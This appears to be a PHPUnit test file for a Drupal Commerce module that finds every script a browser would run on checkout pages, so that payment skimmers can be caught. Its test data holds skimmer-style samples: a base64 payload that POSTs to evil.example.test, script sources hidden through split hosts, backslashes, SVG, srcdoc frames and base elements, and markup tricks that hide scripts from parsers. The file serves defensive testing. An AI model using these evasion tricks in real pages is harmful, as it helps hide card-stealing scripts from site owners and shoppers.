<?php

declare(strict_types=1);

namespace Drupal\Tests\commerce_payment_page_integrity\Unit;

use Drupal\commerce_payment_page_integrity\Inventory\ExtractionResult;
use Drupal\commerce_payment_page_integrity\Inventory\Integrity;
use Drupal\commerce_payment_page_integrity\Inventory\ObservedScript;
use Drupal\commerce_payment_page_integrity\Inventory\ScriptExtractor;
use Drupal\commerce_payment_page_integrity\Inventory\ScriptType;
use Drupal\Tests\UnitTestCase;
use PHPUnit\Framework\Attributes\CoversClass;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\Attributes\Group;

/**
 * Tests finding the scripts a browser would run in a page.
 */
#[CoversClass(ScriptExtractor::class)]
#[CoversClass(ExtractionResult::class)]
#[CoversClass(ObservedScript::class)]
#[Group('commerce_payment_page_integrity')]
class ScriptExtractorTest extends UnitTestCase {

  /**
   * The site base URL, with a base path.
   */
  private const string BASE = 'https://shop.example.test/store/';

  /**
   * Extracts from a document.
   *
   * @param string $html
   *   The document.
   *
   * @return array<string, \Drupal\commerce_payment_page_integrity\Inventory\ObservedScript>
   *   Scripts keyed by "type:identifier".
   */
  protected function extract(string $html): array {
    $result = (new ScriptExtractor())->extract($html, 'https://shop.example.test/store/checkout/7/review', self::BASE);
    $scripts = [];
    foreach ($result->scripts as $script) {
      $scripts[$script->type->value . ':' . $script->identifier] = $script;
    }
    return $scripts;
  }

  /**
   * A realistic page: local, external, inline and non-executable scripts.
   */
  public function testRealisticPage(): void {
    $inline = "\n  window.dataLayer = window.dataLayer || [];\n";
    $html = <<<HTML
<!DOCTYPE html>
<html><head>
<script src="/store/core/misc/drupal.js?v=11.4.14"></script>
<script type="application/json" data-drupal-selector="drupal-settings-json">{"path":{}}</script>
<script type="application/ld+json">{"@type":"Product"}</script>
<script src="https://js.example.test/v3/?advancedFraudSignals=false#frag" defer></script>
<script>{$inline}</script>
</head><body>
<script src="//cdn.example.test/lib.js"></script>
<script src="../../modules/contrib/pay/js/pay.js"></script>
<script type="module" src="/store/modules/contrib/pay/js/module.mjs"></script>
<script type="text/javascript; charset=utf-8">var a = 1;</script>
<script type="application/vnd.drupal-ajax" data-big-pipe-replacement-for-placeholder-with-id="x">[]</script>
<script type="text/template"><div></div></script>
<script>   </script>
<script src="/core/misc/outside-base-path.js"></script>
<script src="https://shop.example.test:8443/store/core/misc/other-port.js"></script>
<a href="JavaScript:void(0)" onclick="go()">x</a><img src="x.png" onerror="y()">
</body></html>
HTML;
    $result = (new ScriptExtractor())->extract($html, 'https://shop.example.test/store/checkout/7/review', self::BASE);
    $scripts = $this->extract($html);
    $this->assertSame([
      'file:core/misc/drupal.js',
      'external:https://js.example.test/v3/?advancedFraudSignals=false',
      'inline:' . Integrity::hash($inline),
      'external:https://cdn.example.test/lib.js',
      'file:modules/contrib/pay/js/pay.js',
      'file:modules/contrib/pay/js/module.mjs',
      'inline:' . Integrity::hash('var a = 1;'),
      'external:https://shop.example.test/core/misc/outside-base-path.js',
      'external:https://shop.example.test:8443/store/core/misc/other-port.js',
    ], array_keys($scripts));
    $this->assertSame(Integrity::hash($inline), $scripts['inline:' . Integrity::hash($inline)]->hash, 'Inline content is hashed byte for byte, whitespace included.');
    $this->assertSame('window.dataLayer = window.dataLayer || [];', $scripts['inline:' . Integrity::hash($inline)]->excerpt);
    $this->assertNull($scripts['file:core/misc/drupal.js']->hash, 'Files are hashed separately.');
    $this->assertSame('https://shop.example.test/store/core/misc/drupal.js?v=11.4.14', $scripts['file:core/misc/drupal.js']->url);
    $this->assertSame(3, $result->inlineHandlers, 'Two handlers and one javascript: link.');
  }

  /**
   * Inline excerpts are redacted.
   */
  public function testInlineExcerptRedacted(): void {
    $scripts = $this->extract('<script>var customer = "jane@example.test", card = "4111111111111111";</script>');
    $script = reset($scripts);
    $this->assertInstanceOf(ObservedScript::class, $script);
    $this->assertSame('var customer = "[email removed]", card = "[number removed]";', $script->excerpt);
  }

  /**
   * Malformed markup still yields what a browser would run.
   */
  public function testMalformedMarkup(): void {
    $scripts = $this->extract('<div><p>unclosed <script src="/store/a.js"></script><script>b()</script><table><script src="https://x.example.test/c.js">');
    $this->assertSame(['file:a.js', 'inline:' . Integrity::hash('b()'), 'external:https://x.example.test/c.js'], array_keys($scripts));
    $this->assertSame([], $this->extract(''));
    $this->assertSame([], $this->extract('<p>No scripts.</p>'));
  }

  /**
   * Script sources written the ways browsers forgive are still found.
   *
   * A skimmer that splits its address with a new line, starts it with a
   * backslash, hides it in an SVG script, in a data: URL, in a same-origin
   * srcdoc frame, or moves every relative script with a base element must not
   * be invisible to the inventory and the scheduled check.
   */
  public function testEvasiveSources(): void {
    $payload = 'fetch("https://evil.example.test/c", {method: "POST"});';
    $html = '<!DOCTYPE html><html><head>'
      . '<script src="https://evil.exa&#10;mple.test/split.js"></script>'
      . '<script src="/\\evil.example.test/backslash.js"></script>'
      . '<script src="data:text/javascript;base64,' . base64_encode($payload) . '"></script>'
      . '<script src="data:,' . rawurlencode('steal()') . '"></script>'
      . '</head><body>'
      . '<svg><script src="https://js.example.test/decoy.js" href="https://evil.example.test/svg.js"></script>'
      . '<script xlink:href="https://evil.example.test/xlink.js"></script></svg>'
      . '<iframe srcdoc="&lt;script src=&quot;https://evil.example.test/frame.js&quot;&gt;&lt;/script&gt;&lt;script&gt;inFrame()&lt;/script&gt;"></iframe>'
      . '</body></html>';
    $this->assertSame([
      'external:https://evil.example.test/split.js',
      'external:https://evil.example.test/backslash.js',
      'inline:' . Integrity::hash($payload),
      'inline:' . Integrity::hash('steal()'),
      // The parser cannot tell an SVG script from an HTML one a browser
      // placed after leaving the SVG, so both sources are inventoried.
      'external:https://js.example.test/decoy.js',
      'external:https://evil.example.test/svg.js',
      'external:https://evil.example.test/xlink.js',
      'external:https://evil.example.test/frame.js',
      'inline:' . Integrity::hash('inFrame()'),
    ], array_keys($this->extract($html)));
  }

  /**
   * A base element moves every relative script, as it does in a browser.
   */
  public function testBaseElement(): void {
    $html = '<html><head><base href="https://evil.example.test/"><base href="https://other.example.test/"><script src="/store/core/misc/drupal.js?v=1"></script><script src="js/pay.js"></script></head></html>';
    $this->assertSame([
      'external:https://evil.example.test/store/core/misc/drupal.js?v=1',
      'external:https://evil.example.test/js/pay.js',
    ], array_keys($this->extract($html)));

    // A base on the site itself changes only how relative paths resolve.
    $scripts = $this->extract('<html><head><base href="/store/modules/pay/"><script src="pay.js"></script></head></html>');
    $this->assertSame(['file:modules/pay/pay.js'], array_keys($scripts));
  }

  /**
   * Duplicates collapse to one script.
   */
  public function testDuplicates(): void {
    $scripts = $this->extract('<script src="/store/a.js?v=1"></script><script src="/store/a.js?v=2"></script><script>x</script><script>x</script>');
    $this->assertCount(2, $scripts);
  }

  /**
   * URL resolution cases.
   *
   * @return array<string, array{string, string, string|null}>
   *   Reference, base and expected absolute URL.
   */
  public static function resolveProvider(): array {
    return [
      'absolute' => ['https://a.example.test/x.js', 'https://shop.example.test/', 'https://a.example.test/x.js'],
      'protocol relative' => ['//a.example.test/x.js', 'https://shop.example.test/', 'https://a.example.test/x.js'],
      'root relative' => ['/x.js?v=1', 'https://shop.example.test/a/b', 'https://shop.example.test/x.js?v=1'],
      'relative' => ['x.js', 'https://shop.example.test/a/b', 'https://shop.example.test/a/x.js'],
      'dot segments' => ['/a/../b/./c.js', 'https://shop.example.test/', 'https://shop.example.test/b/c.js'],
      'case' => ['HTTPS://A.EXAMPLE.TEST/X.js', 'https://shop.example.test/', 'https://a.example.test/X.js'],
      'fragment dropped' => ['/x.js#y', 'https://shop.example.test/', 'https://shop.example.test/x.js'],
      'data' => ['data:text/javascript,1', 'https://shop.example.test/', NULL],
      'javascript' => ['javascript:alert(1)', 'https://shop.example.test/', NULL],
      // Browsers drop tabs and new lines anywhere in a URL, strip leading and
      // trailing control characters, and percent-encode the others.
      'new line' => ["/x\n.js", 'https://shop.example.test/', 'https://shop.example.test/x.js'],
      'tab in host' => [
        "https://evil.exa\tmple.test/x.js",
        'https://shop.example.test/',
        'https://evil.example.test/x.js',
      ],
      'leading form feed' => [
        "\x0C//evil.example.test/x.js",
        'https://shop.example.test/',
        'https://evil.example.test/x.js',
      ],
      'other control character' => ["/x\x01.js", 'https://shop.example.test/', 'https://shop.example.test/x%01.js'],
      // In an http(s) URL a backslash is a slash, except in the query.
      'backslash' => [
        '/\\evil.example.test/x.js?a\\b',
        'https://shop.example.test/',
        'https://evil.example.test/x.js?a\\b',
      ],
      'empty' => ['', 'https://shop.example.test/', NULL],
      'only white space' => [" \t\n", 'https://shop.example.test/', NULL],
    ];
  }

  /**
   * Tests URL resolution.
   */
  #[DataProvider('resolveProvider')]
  public function testResolve(string $reference, string $base, ?string $expected): void {
    $this->assertSame($expected, ScriptExtractor::resolve($reference, $base));
  }

  /**
   * Local path detection honors host, port and base path.
   */
  public function testLocalPath(): void {
    $this->assertSame('core/misc/drupal.js', ScriptExtractor::localPath('https://shop.example.test/store/core/misc/drupal.js', self::BASE));
    $this->assertSame('core/misc/drupal.js', ScriptExtractor::localPath('https://shop.example.test:443/store/core/misc/drupal.js', self::BASE));
    $this->assertSame('a b.js', ScriptExtractor::localPath('https://shop.example.test/store/a%20b.js', self::BASE));
    $this->assertNull(ScriptExtractor::localPath('https://shop.example.test/elsewhere/a.js', self::BASE));
    $this->assertNull(ScriptExtractor::localPath('https://cdn.example.test/store/a.js', self::BASE));
    $this->assertNull(ScriptExtractor::localPath('http://shop.example.test/store/a.js', self::BASE), 'Another scheme is another port.');
    $this->assertNull(ScriptExtractor::localPath('https://shop.example.test/store/', self::BASE));
  }

  /**
   * Markup a browser parses into a script the parser does not see.
   *
   * @return array<string, array{string}>
   *   Documents that each hide one script from the HTML5 parser.
   */
  public static function hiddenScriptProvider(): array {
    return [
      // A browser parses noscript as raw text when scripting is on, so the
      // script after the first </noscript> runs; a parser without scripting
      // reads it as an attribute value.
      'noscript in body' => ['<body><noscript><p title="</noscript><script>steal()</script>"></p></noscript></body>'],
      'noscript in head' => ['<html><head><noscript><style></noscript><script>steal()</script></style></noscript></head><body></body></html>'],
      // In SVG, style and the other raw text elements hold markup.
      'svg style' => ['<body><svg><style><script>steal()</script></style></svg></body>'],
      'svg xmp' => ['<body><svg><xmp><script>steal()</script></xmp></svg></body>'],
      'svg title' => ['<body><svg><title><script>steal()</script></title></svg></body>'],
      // <!---> is a complete, empty comment.
      'abrupt comment' => ['<body><!---><script>steal()</script>--></body>'],
      // An end tag ends raw text whatever follows its name.
      'end tag with a space' => ['<body><style>p{}</style ><script>steal()</script><style>a{}</style></body>'],
      // A decoy the parser builds where a browser has a comment must not
      // stand in for the script it missed.
      'decoy in a comment' => ['<body><style>p{}</style ><!-- </style><script>decoy()</script> --><!---><script>steal()</script>--></body>'],
      // The parser reads the script to "</script>"; a browser runs less.
      'script end tag with a space' => ['<body><script>a()</script ><script>steal()</script></body>'],
      // Where an svg makes the context uncertain, a comment inside style
      // content is not trusted to hide anything.
      // In a script, "<!--<script>" makes the next "</script>" text, so a
      // browser runs more code than the parser hashed.
      'double escaped script' => ['<body><script><!--<script>document.write("x")</script>steal()--></script></body>'],
      'svg style comment' => ['<body><svg><p><style><!--</style><!---><script>steal()</script>--></style></p></svg></body>'],
    ];
  }

  /**
   * A script hidden from the parser is counted, not silently dropped.
   *
   * @param string $html
   *   The document.
   */
  #[DataProvider('hiddenScriptProvider')]
  public function testHiddenScriptsAreCounted(string $html): void {
    $result = (new ScriptExtractor())->extract($html, 'https://shop.example.test/store/checkout/7/review', self::BASE);
    $this->assertGreaterThanOrEqual(1, $result->unparsedScripts);
  }

  /**
   * Ordinary pages have no unparsed scripts.
   */
  public function testNoUnparsedScriptsInOrdinaryMarkup(): void {
    $html = '<!DOCTYPE html><html><head><script src="/store/a.js"></script>'
      . '<script>document.write("<script src=\'/store/b.js\'><\/script>");</script>'
      . '<noscript><img src="/store/pixel.gif" alt=""></noscript></head>'
      . '<body><template><script>t()</script></template><SCRIPT>x()</SCRIPT>'
      . '<svg><script href="/store/c.js"></script></svg><p>&lt;script&gt; is escaped text.</p>'
      . '<iframe srcdoc="&lt;script&gt;inFrame()&lt;/script&gt;"></iframe></body></html>';
    $result = (new ScriptExtractor())->extract($html, 'https://shop.example.test/store/checkout/7/review', self::BASE);
    $this->assertSame(0, $result->unparsedScripts);
  }

  /**
   * Script tags a browser never runs are not unparsed scripts.
   *
   * @return array<string, array{string}>
   *   Documents whose script tags are commented out or text.
   */
  public static function inertScriptTagProvider(): array {
    return [
      'commented out' => ['<html><head><!-- <script src="/store/old.js"></script> --></head><body><p>x</p></body></html>'],
      'commented out, bang' => ['<body><!-- <script>old()</script> --!><p>x</p></body>'],
      'conditional comment' => ['<html><head><!--[if lt IE 9]><script src="/store/html5shiv.js"></script><![endif]--></head><body></body></html>'],
      'downlevel-revealed comment' => ['<html><head><!--[if !IE]><!--><script src="/store/modern.js"></script><!--<![endif]--></head></html>'],
      'textarea' => ['<body><textarea><script>alert(1)</script></textarea></body>'],
      'title' => ['<html><head><title>&lt;script&gt; <script>x</script></title></head></html>'],
      'style' => ['<head><style>/* <script>x</script> */ p { color: red; }</style></head>'],
      'noscript' => ['<body><noscript><script src="/store/fallback.js"></script></noscript></body>'],
      'attribute' => ['<body><div data-example="<script>x()</script>"></div></body>'],
      'unterminated comment' => ['<body><p>x</p><!-- <script>old()</script>'],
    ];
  }

  /**
   * Commented-out and textual script tags count as nothing.
   *
   * @param string $html
   *   The document.
   */
  #[DataProvider('inertScriptTagProvider')]
  public function testInertScriptTags(string $html): void {
    $result = (new ScriptExtractor())->extract($html, 'https://shop.example.test/store/checkout/7/review', self::BASE);
    $this->assertSame(0, $result->unparsedScripts);
  }

  /**
   * A script's source is found wherever a browser would take it from.
   *
   * The parser keeps content after a <p> or in <desc> inside the SVG element,
   * where a browser has already left SVG, so the script is an HTML one and
   * runs from its src.
   */
  public function testScriptsThatLeftSvg(): void {
    $html = '<body><svg><p><script src="https://evil.example.test/breakout.js"></script></p></svg>'
      . '<svg><desc><script src="https://evil.example.test/desc.js"></script></desc></svg></body>';
    $scripts = $this->extract($html);
    $this->assertArrayHasKey('external:https://evil.example.test/breakout.js', $scripts);
    $this->assertArrayHasKey('external:https://evil.example.test/desc.js', $scripts);
  }

  /**
   * Every way of writing an inline handler or javascript: URL is counted.
   */
  public function testInlineHandlerForms(): void {
    $html = '<body><a href="java&#10;script:steal()">a</a><a href="&#1;javascript:steal()">b</a>'
      . '<form action="javascript:steal()"><button formaction="JavaScript:steal()">c</button></form>'
      . '<iframe src="javascript:steal()"></iframe><svg><a xlink:href="javascript:steal()"><text>d</text></a></svg>'
      . '<a href="/store/javascript:not-a-url">e</a></body>';
    $result = (new ScriptExtractor())->extract($html, 'https://shop.example.test/store/checkout/7/review', self::BASE);
    $this->assertSame(6, $result->inlineHandlers);
  }

  /**
   * Keys depend on type and identifier only.
   */
  public function testKeys(): void {
    $a = new ObservedScript(ScriptType::File, 'a.js', 'sha384-x');
    $b = new ObservedScript(ScriptType::File, 'a.js', 'sha384-y');
    $c = new ObservedScript(ScriptType::External, 'a.js');
    $this->assertSame($a->key(), $b->key());
    $this->assertNotSame($a->key(), $c->key());
    $this->assertSame(64, strlen($a->key()));
    $this->assertSame('sha384-z', $a->withHash('sha384-z')->hash);
  }

}
